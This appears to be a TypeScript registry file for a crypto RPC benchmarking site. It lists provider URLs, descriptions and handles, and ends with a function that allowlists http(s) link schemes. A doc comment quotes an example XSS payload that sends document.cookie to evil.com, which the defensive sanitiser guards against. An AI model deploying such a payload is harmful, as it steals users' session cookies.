  "fetchai-official": {
    url: "https://rpc-fetchhub.fetch.ai",
    description:
      "Fetch.ai official public Tendermint RPC node for the FetchHub-4 mainnet. Keyless endpoint maintained by the Fetch.ai / ASI Alliance team.",
    twitter: "@Fetch_ai",
  },

  // ─── Shentu providers (bench 254) ────────────────────────────────────
  "shentu-official": {
    url: "https://www.shentu.technology",
    description:
      "Shentu Chain official public Tendermint RPC node for the shentu-2.2 mainnet. Keyless endpoint maintained by the CertiK / Shentu Foundation team.",
    twitter: "@ShentuChain",
  },

  // ─── MANTRA Chain providers (bench 255) ──────────────────────────────
  "mantrachain-official": {
    url: "https://www.mantrachain.io",
    description:
      "MANTRA Chain official public Tendermint RPC node for the mantra-1 mainnet. Keyless endpoint for real-world asset tokenization on Cosmos.",
    twitter: "@MANTRA_Chain",
  },
  itrocket: {
    url: "https://itrocket.net",
    description:
      "ITRocket community validator and public RPC operator. Provides keyless Tendermint RPC endpoints for multiple Cosmos SDK chains.",
    twitter: "@ITRocketTeam",
  },


  // ─── Band Protocol providers (bench 256) ────────────────────────────
  "band-official": {
    url: "https://www.bandprotocol.com",
    description:
      "Band Protocol official public Tendermint RPC node for the laozi-mainnet. Keyless endpoint maintained by the Band Protocol team.",
    twitter: "@BandProtocol",
  },
  stakewolle: {
    url: "https://stakewolle.com",
    description:
      "Stakewolle community validator and public RPC provider. Runs keyless Tendermint RPC endpoints for multiple Cosmos SDK chains.",
    twitter: "@stakewolle",
  },

  // ─── cheqd providers (bench 257) ─────────────────────────────────────
  "cheqd-official": {
    url: "https://cheqd.io",
    description:
      "cheqd official public Tendermint RPC node for cheqd-mainnet-1. Keyless endpoint maintained by the cheqd Network team.",
    twitter: "@cheqd_io",
  },
  nodestake: {
    url: "https://nodestake.org",
    description:
      "NodeStake community validator and public RPC operator. Provides keyless Tendermint RPC endpoints for multiple Cosmos SDK chains.",
    twitter: "@NodeStake",
  },


  // ─── ICON providers (bench 258) ──────────────────────────────────────
  "icon-solidwallet": {
    url: "https://www.icondev.io",
    description:
      "ICON Foundation official public RPC node at ctz.solidwallet.io. Keyless icx_getLastBlock endpoint maintained by the ICON Foundation.",
    twitter: "@helloiconworld",
  },
  "icon-community": {
    url: "https://icon.community",
    description:
      "ICON Community public RPC at api.icon.community. Keyless icx_getLastBlock endpoint run by the ICON community.",
    twitter: "@helloiconworld",
  },
  iconblockchain: {
    description:
      "iconblockchain.xyz community-operated public ICON RPC node. Keyless icx_getLastBlock endpoint.",
  },
  // ─── Nano providers (bench 335) ──────────────────────────────────────
  natrium: {
    url: "https://natrium.io",
    description:
      "Natrium is an open-source Nano wallet. Its backend exposes a keyless public Nano node RPC at app.natrium.io/api.",
  },
  rainstorm: {
    description:
      "Rainstorm community public Nano node RPC at rainstorm.city/api. Keyless, 5,000 requests a day per client.",
  },
  nanoslo: {
    description:
      "NanOslo community public Nano node RPC proxy at nanoslo.0x.no/proxy. Keyless, rate-limited per client.",
  },
  bitrequest: {
    url: "https://bitrequest.io",
    description:
      "Bitrequest is a crypto point-of-sale app. It runs a keyless public Nano node RPC at www.bitrequest.app:8020.",
  },
  // ─── Union providers (bench 253) ─────────────────────────────────────
  "nodes-guru": {
    url: "https://nodes.guru",
    description:
      "Nodes.Guru community validator and public RPC operator. Runs keyless Tendermint RPC endpoints for multiple Cosmos SDK chains including Union.",
    twitter: "@nodes_guru",
  },
  stakeandrelax: {
    url: "https://stakeandrelax.net",
    description:
      "Stake And Relax community validator providing public keyless Tendermint RPC for Cosmos SDK chains including Union.",
    twitter: "@StakeAndRelax",
  },
  highstakes: {
    url: "https://highstakes.ch",
    description:
      "High Stakes Swiss validator and public RPC operator. Provides keyless Tendermint RPC endpoints for multiple Cosmos SDK chains including Union.",
    twitter: "@HighStakesCH",
  },

  // ─── Official URLs, researched and verified 2026-10-09 ────────
  // 192 product pages were rendering with no outbound link at all, because
  // the link block needs a registry entry and these providers had none.
  // Each URL below was fetched: it answers, its final host is the one we
  // asked for, it carries no domain-broker boilerplate, and the page names
  // the product. URL only, no description: a verified link is worth
  // publishing on its own and prose can follow. Several rows of one brand
  // (market categories, numbered validators) share a host on purpose.
  // Still unpublished on purpose: a joint-venture validator with no site of
  // its own, and three destinations whose evidence was too thin.
  "0g-official": { url: "https://0g.ai" },
  aave: { url: "https://aave.com" },
  aerodrome: { url: "https://aerodrome.finance" },
  "agoric-official": { url: "https://agoric.com" },
  alphafi: { url: "https://alphafi.xyz" },
  alphaticks: { url: "https://alphaticks.io" },
  "anchorage-by-figment": { url: "https://www.anchorage.com" },
  "ansem-io": { url: "https://ansem.io" },
  "apex-protocol": { url: "https://www.apex.exchange" },
  "archway-official": { url: "https://archway.io" },
  arguspad: { url: "https://argus.world" },
  asxn: { url: "https://www.asxn.xyz" },
  "asymmetric-research": { url: "https://asymmetric.com" },
  "b-harvest": { url: "https://altuslabs.io" },
  "banana-gun": { url: "https://bananagun.io" },
  benqi: { url: "https://benqi.fi" },
  "berachain-official": { url: "https://berachain.com" },
  blinklabs: { url: "https://blinklabs.xyz" },
  bloom: { url: "https://www.bloombot.app" },
  "boba-official": { url: "https://boba.network" },
  "bonk-fun": { url: "https://bonk.fun" },
  bonkbot: { url: "https://bonkbot.io" },
  cap: { url: "https://cap.app" },
  "celo-official": { url: "https://celo.org" },
  centrifuge: { url: "https://centrifuge.io" },
  cetus: { url: "https://cetus.zone" },
  chainflip: { url: "https://chainflip.io" },
  "chiliz-official": { url: "https://chiliz.com" },
  coingecko: {
    url: "https://coingecko.com",
    description:
      "Crypto price and market data API built around a curated coin list, with exchange and on-chain DEX data. Keyless public tier, demo key and paid plans over REST.",
    twitter: "@coingecko",
  },
  "compound-finance": { url: "https://compound.xyz" },
  "conflux-global": { url: "https://confluxnetwork.org" },
  "conflux-official": { url: "https://confluxnetwork.org" },
  "convex-finance": { url: "https://convexfinance.com" },
  "coreum-official": { url: "https://tx.org" },
  cowswap: { url: "https://cow.fi" },
  "cp0x-by-stakr-space": { url: "https://stakr.space" },
  "cronos-official": { url: "https://cronos.com" },
  "cronos-zkevm-official": { url: "https://zkevm.cronos.org" },
  "curve-finance": { url: "https://curve.finance" },
  definitive: { url: "https://definitive.fi" },
  dolomite: { url: "https://dolomite.io" },
  ecostake: { url: "https://www.ecostake.com" },
  "ekubo-protocol": { url: "https://ekubo.org" },
  elrond: { url: "https://multiversx.com" },
  "enigma-hypedexer-com-x-meria": { url: "https://hypedexer.com" },
  "ether-fi": { url: "https://www.ether.fi" },
  "etherlink-official": { url: "https://www.etherlink.com" },
  euler: { url: "https://www.euler.finance" },
  "fantom-official": { url: "https://fantom.foundation" },
  figment: { url: "https://www.figment.io" },
  flap: { url: "https://flap.sh" },
  flowdex: { url: "https://www.flowdesk.co" },
  fluid: { url: "https://fluid.io" },
  "frax-finance": { url: "https://frax.com" },
  "fraxtal-official": { url: "https://frax.com" },
  g4mm4: { url: "https://www.g4mm4.io" },
  "gains-network": { url: "https://gains.trade", referralUrl: "https://gains.trade/trading?ref=openchainbench" },
  galaxydigital: { url: "https://www.galaxy.com" },
  "gnosis-official": { url: "https://www.gnosis.io" },
  "gravity-official": { url: "https://gravity.xyz" },
  "haqq-official": { url: "https://haqq.network" },
  "harmony-s0": { url: "https://harmony.one" },
  humidifi: { url: "https://humidifi.xyz" },
  "hydration-official": { url: "https://hydration.net" },
  "hyper-foundation-1": { url: "https://hyperfoundation.org" },
  "hyper-foundation-2": { url: "https://hyperfoundation.org" },
  "hyper-foundation-3": { url: "https://hyperfoundation.org" },
  "hyper-foundation-4": { url: "https://hyperfoundation.org" },
  "hyper-foundation-5": { url: "https://hyperfoundation.org" },
  hyperlend: { url: "https://hyperlend.finance" },
  "hyperliquid-hip3": { url: "https://hyperliquid.xyz" },
  "hypurrcorea-spacebar-x-despread": { url: "https://hypurrcorea.com" },
  "infinitefield-xyz": { url: "https://infinitefield.xyz" },
  io: { url: "https://entropy.io" },
  "iotex-mirror": { url: "https://iotex.io" },
  justlend: { url: "https://justlend.org" },
  "kalshi-all": { url: "https://kalshi.com" },
  "kalshi-crypto": { url: "https://kalshi.com" },
  "kalshi-politics": { url: "https://kalshi.com" },
  "kalshi-sports": { url: "https://kalshi.com" },
  kamino: { url: "https://kamino.com" },
  "katana-official": { url: "https://katana.network" },
  kinetiq: { url: "https://kinetiq.xyz" },
  letsbonk: { url: "https://letsbonk.fun" },
  lido: { url: "https://lido.fi" },
  liquid8: { url: "https://pocketprotector.xyz" },
  "lista-dao": { url: "https://lista.org" },
  "long-xyz": { url: "https://long.xyz" },
  "maple-finance": { url: "https://maple.finance" },
  meria: { url: "https://meria.com" },
  "metamask-alt": { url: "https://metamask.io" },
  meteora: { url: "https://www.meteora.ag" },
  mevblocker: { url: "https://mevblocker.io" },
  mkts: { url: "https://markets.xyz" },
  moonwell: { url: "https://moonwell.fi" },
  morpho: { url: "https://morpho.org" },
  "navi-protocol": { url: "https://naviprotocol.io" },
  "neox-official-1": { url: "https://x.neo.org" },
  "neox-official-2": { url: "https://x.neo.org" },
  nethermind: { url: "https://www.nethermind.io" },
  "nibiru-official": { url: "https://nibiru.fi" },
  re: { url: "https://re.xyz" },
  "reya-official": { url: "https://reya.xyz" },
  "rhea-finance": { url: "https://rhea.finance" },
  "rocket-pool": { url: "https://rocketpool.net" },
  sanctum: { url: "https://sanctum.so" },
  securitize: { url: "https://securitize.io" },
  "soneium-official": { url: "https://soneium.org" },
  "sonic-official": { url: "https://soniclabs.com" },
  stader: { url: "https://staderlabs.com" },
  "stake-link": { url: "https://stake.link" },
  stavr: { url: "https://stavr.tech" },
  stonkfun: { url: "https://www.stonkfun.xyz" },
  sun: { url: "https://sun.io" },
  "superseed-official": { url: "https://superseed.xyz" },
  "tac-official": { url: "https://tac.build" },
  "taiko-official": { url: "https://taiko.xyz" },
  "tatum-zebra": { url: "https://tatum.io" },
  "tempo-official": { url: "https://tempo.xyz" },
  "thorchain-dex": { url: "https://thorchain.org" },
  "unichain-official": { url: "https://unichain.org" },
  unifra: { url: "https://unifra.io" },
  uniswap: { url: "https://uniswap.org" },
  "usd-ai": { url: "https://usd.ai" },
  validao: { url: "https://validao.xyz" },
  "vana-official": { url: "https://vana.org" },
  velodrome: { url: "https://velodrome.finance" },
  venus: { url: "https://venus.io" },
  "warden-official": { url: "https://wardenprotocol.org" },
  "wemix-official": { url: "https://www.wemix.com" },
  "world-liberty-financial": { url: "https://worldlibertyfinancial.com" },
  "xdc-erpc": { url: "https://xdc.org" },
  "xpla-official": { url: "https://conx.xyz" },
  "xrplevm-official": { url: "https://xrplevm.org" },
  "zigchain-official": { url: "https://zigchain.com" },
  "zircuit-official": { url: "https://www.zircuit.com" },
  "zksync-official": { url: "https://zksync.io" },

  "o1-exchange": { url: "https://o1.exchange" },
  "oasis-official": { url: "https://oasis.net" },
  "ondo-finance": { url: "https://ondo.finance" },
  "orai-official": { url: "https://orai.io" },
  orca: { url: "https://www.orca.so" },
  pendle: { url: "https://www.pendle.finance" },
  pepeboost: { url: "https://docs.pepeboost.io" },
  "persistence-official": { url: "https://persistence.one" },
  "polymarket-all": { url: "https://polymarket.com" },
  "polymarket-crypto": { url: "https://polymarket.com" },
  "polymarket-other": { url: "https://polymarket.com" },
  "polymarket-politics": { url: "https://polymarket.com" },
  "polymarket-sports": { url: "https://polymarket.com" },
  pons: { url: "https://ponsfamily.com" },
  "pons-family": { url: "https://ponsfamily.com" },
  "pulsechain-official": { url: "https://pulsechain.com" },
  pump: { url: "https://pump.fun", referralUrl: "https://pump.fun/u/SweetNearSlicer" },
  pumpfun: { url: "https://pump.fun", referralUrl: "https://pump.fun/u/SweetNearSlicer" },
  quickswap: { url: "https://quickswap.exchange" },
  // Embedded wallet vendors, bench 309 (2026-10-29). URL and handle read
  // from each vendor's own site footer that day.
  privy: {
    url: "https://www.privy.io",
    description: "Embedded wallet and authentication SDK, billed per monthly active user plus signatures. Privy describes itself as a Stripe company.",
    twitter: "@privy_io",
  },
  dynamic: {
    url: "https://www.dynamic.xyz",
    description: "Authentication, embedded wallet and key management SDK, billed per monthly active user.",
    twitter: "@dynamic_xyz",
  },
  turnkey: {
    url: "https://www.turnkey.com",
    description: "Private key management API for creating wallets and signing transactions, billed per signature.",
    twitter: "@turnkeyhq",
  },
  web3auth: {
    url: "https://web3auth.io",
    description: "Authentication and key management SDKs that create user wallets from social and email logins, billed per monthly active wallet. Part of Consensys.",
    twitter: "@web3auth",
  },
  magic: {
    url: "https://magic.link",
    description: "Non-custodial embedded wallets with email and social login, billed per monthly active wallet plus signatures.",
    twitter: "@magic_labs",
  },
  getpara: {
    url: "https://www.getpara.com",
    description: "Non-custodial embedded wallet SDK built on MPC, for EVM, Solana and Cosmos, billed per monthly active user.",
    twitter: "@get_para",
  },
  openfort: {
    url: "https://www.openfort.io",
    description: "Open-source, self-hostable wallet SDK for stablecoin products, billed per wallet operation.",
    twitter: "@openfort_hq",
  },
  circle: {
    url: "https://www.circle.com",
    description: "Issuer of USDC and EURC. Its developer platform includes Circle Wallets, an API for embedding wallets, billed per monthly active wallet.",
    twitter: "@circle",
  },
  reown: {
    url: "https://reown.com",
    description: "Wallet connection and onboarding infrastructure, formerly WalletConnect. AppKit adds email and social login with embedded wallets, billed per monthly active user.",
    twitter: "@reown_",
  },
  zerodev: {
    url: "https://zerodev.app",
    description: "Smart account infrastructure: embedded wallets, gas sponsorship, session keys and chain abstraction, billed in credits.",
    twitter: "@zerodev",
  },
  crossmint: {
    url: "https://www.crossmint.com",
    description: "Stablecoin infrastructure APIs for wallets, payments, onramps and compliance.",
    twitter: "@crossmint",
  },
  // Server and agent wallet vendors, bench 310 (2026-10-29).
  lit: {
    url: "https://www.litprotocol.com",
    description: "Open-source network for threshold key management and verifiable execution; signing is billed from prepaid credits.",
    twitter: "@litprotocol",
  },
  portal: {
    url: "https://www.portalhq.io",
    description: "MPC key-management and wallet SDK used by stablecoin and fintech companies to create wallets and move funds on-chain.",
    twitter: "@portal_hq",
  },
  dfns: {
    url: "https://www.dfns.co",
    description: "Wallet-as-a-service and key-management API for banks, fintechs and institutions, sold on annual plans.",
    twitter: "@dfnsHQ",
  },
  // Paymaster and bundler vendors, bench 312 (2026-10-30).
  pimlico: {
    url: "https://www.pimlico.io",
    description: "ERC-4337 bundler and paymaster infrastructure: sponsored gas and ERC-20 gas payment on 100+ EVM chains.",
    twitter: "@pimlicoHQ",
  },
  etherspot: {
    url: "https://etherspot.io",
    description: "Account abstraction stack with the Skandha bundler and the Arka paymaster, billed in prepaid API credits.",
    twitter: "@etherspot",
  },
  candide: {
    url: "https://www.candide.dev",
    description: "Open-source ERC-4337 bundler, paymaster and Safe-based smart account SDK.",
    twitter: "@candidelabs",
  },
};

/**
 * Scheme allowlist for any registry URL that ends up in an `<a href>` or
 * JSON-LD `sameAs` field. React does not block `javascript:` schemes on
 * `<a>` (it only warns in dev), so a malicious PR could inject
 * `javascript:fetch('//evil.com?'+document.cookie)` and exfiltrate
 * same-origin cookies/localStorage when the link is clicked.
 *
 * Returns the URL when safe, `undefined` when the scheme isn't http(s).
 * Callers should treat undefined as "no link" rather than rendering raw.
 */
export function safeRegistryURL(raw: string | undefined): string | undefined {
  if (!raw) return undefined;
  try {
    const u = new URL(raw);
    if (u.protocol === "http:" || u.protocol === "https:") return raw;
  } catch {
    // not a parseable URL — drop it
  }
  return undefined;
}

export function getProviderRegistry(slug: string): ProviderRegistryEntry | undefined {
  const entry = PROVIDER_REGISTRY[slug.toLowerCase()];
  if (!entry) return undefined;
  // Sanitise every URL-bearing field at the access boundary so render
  // sites don't have to remember to filter.
  return {
    ...entry,
    url: safeRegistryURL(entry.url) ?? "",
    referralUrl: safeRegistryURL(entry.referralUrl),
    docs: safeRegistryURL(entry.docs),
    github: safeRegistryURL(entry.github),
    blog: safeRegistryURL(entry.blog),
  };
}
